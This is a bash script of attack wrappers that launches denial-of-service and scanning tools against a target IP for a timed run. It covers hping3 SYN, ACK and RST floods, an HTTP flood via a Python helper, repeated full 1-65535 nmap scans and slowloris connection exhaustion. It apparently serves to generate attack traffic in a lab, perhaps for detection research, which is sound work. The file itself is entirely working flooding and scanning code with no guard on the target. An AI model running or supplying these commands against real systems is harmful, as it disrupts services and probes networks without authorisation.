#!/bin/bash
# Attack wrappers. Each runs ONE tool for the whole duration and sends no other traffic.
#   attacks.sh <type> <duration_s> <server_ip> [params...]
#   syn_flood|ack_flood|rst_flood <gap_us>
#   http_flood <rate_req_s> <seed>
#   port_scan <sS|sT> <max_rate>        (repeats full 1-65535 scans until the time is up)
#   conn_exhaustion <sockets> <interval_s>
set -u
TYPE=$1; DUR=$2; SRV=$3; shift 3
HERE=$(cd "$(dirname "$0")" && pwd)
PY=${PYTHON:-python3}
case "$TYPE" in
  syn_flood) exec timeout "$DUR" hping3 -q -S -p 80 -i "u$1" "$SRV" ;;
  ack_flood) exec timeout "$DUR" hping3 -q -A -p 80 -i "u$1" "$SRV" ;;
  rst_flood) exec timeout "$DUR" hping3 -q -R -p 80 -i "u$1" "$SRV" ;;
  http_flood) exec "$PY" "$HERE/http_flood.py" --server "$SRV" --rate "$1" --duration "$DUR" --seed "$2" ;;
  port_scan)
    END=$(( $(date +%s) + DUR ))
    while [ "$(date +%s)" -lt "$END" ]; do
      LEFT=$(( END - $(date +%s) ))
      timeout "$LEFT" nmap "-$1" --send-ip -n -Pn -p 1-65535 --max-rate "$2" --max-retries 0 "$SRV" -oG - | tail -2
    done ;;
  conn_exhaustion) exec timeout "$DUR" slowloris "$SRV" -p 80 -s "$1" --sleeptime "$2" ;;
  *) echo "unknown attack $TYPE" >&2; exit 1 ;;
esac
